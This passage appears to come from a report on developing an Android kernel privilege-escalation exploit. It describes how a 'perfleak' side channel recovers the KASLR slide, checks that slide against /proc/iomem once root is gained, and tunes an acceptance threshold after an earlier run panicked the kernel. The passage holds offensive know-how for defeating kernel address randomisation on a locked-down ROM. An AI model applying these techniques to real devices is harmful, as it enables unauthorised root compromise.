and the driver only uses a slide after **two independent `perfleak` samples agree
on it** (up to 8 tries, abort otherwise). Proof that this is the right answer
rather than a lucky one - root's own `/proc/iomem`:

```
slide from perf   : 0xb8000   (score 1973, then 1822)
  80138000-826b7fff : Kernel code        ->  0x80138000 - 0x80080000 = 0xb8000
```

Two more notes from the same investigation:

* re-running the scorer three times back to back on one boot gave the identical
  slide (`0xb8000`, scores 1990 / 1753 / 1756, margin ~5.3), so the method is
  sound - only the acceptance threshold was not;
* cut down to 12 chains it now prints `SLIDE too-weak best=0xb8000 score=14
  need=600 of 34 pairs` and exits 3, which is the behaviour that would have
  stopped the panic.

`/proc/sys/{kptr_restrict,dmesg_restrict}`, `/proc/kallsyms`, `/proc/iomem` and
`/sys/module/*/sections` are all denied to `uid 2000` on this ROM, so perf really
is the only oracle - there is nothing to cross-check the slide against until
root exists.
